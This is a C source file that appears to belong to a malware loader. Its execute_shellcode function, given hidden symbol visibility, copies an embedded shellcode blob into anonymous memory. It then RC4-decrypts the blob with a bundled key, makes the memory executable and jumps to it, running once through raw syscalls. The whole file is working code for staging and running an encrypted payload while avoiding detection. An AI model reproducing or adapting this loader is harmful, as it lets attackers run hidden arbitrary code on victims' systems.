#define _GNU_SOURCE
#include <sys/mman.h>
#include <stddef.h>

#include "raw_syscalls.h"
#include "shellcode.h"
#include "executor.h"
# include "crypto.h"

static int g_already_ran = 0;

#define DBG_PRINT(message) \
    do { \
        const char msg[] = message; \
        sys_write(2, msg, sizeof(msg) - 1); \
    } while(0)

static inline void *cpymem(void *dest, const void *src, unsigned long n) {
    unsigned char *d = (unsigned char *)dest;
    const unsigned char *s = (const unsigned char *)src;
    for (unsigned long i = 0; i < n; i++) {
        d[i] = s[i];
    }
    return dest;
}

// ADD THE HIDDEN VISIBILITY ATTRIBUTE HERE
__attribute__((visibility("hidden"))) void execute_shellcode(void) {
    if (g_already_ran) return;
    g_already_ran = 1;

    void *buffer = sys_mmap(NULL, sizeof(shellcode), PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (buffer == (void*)-1 || buffer == NULL) {
        DBG_PRINT("[-] Failed to mmap shellcode\n");
        return;
    }

    DBG_PRINT("[-] mmap shellcode success\n");
    cpymem(buffer, shellcode, sizeof(shellcode));

    rc4_decrypt(buffer, sizeof(shellcode), rc4_key, sizeof(rc4_key));

    DBG_PRINT("[-] decryption finished\n");

    if (sys_mprotect(buffer, sizeof(shellcode), PROT_READ | PROT_EXEC) != 0) {
        DBG_PRINT("[-] Failed to make buffer executable RX\n");
        sys_exit(1);
    }

    DBG_PRINT("[+] Executing shellcode...\n");
    void (*func)() = (void(*)())buffer;
    func();

    DBG_PRINT("[+] Shellcode execution finished.\n");
}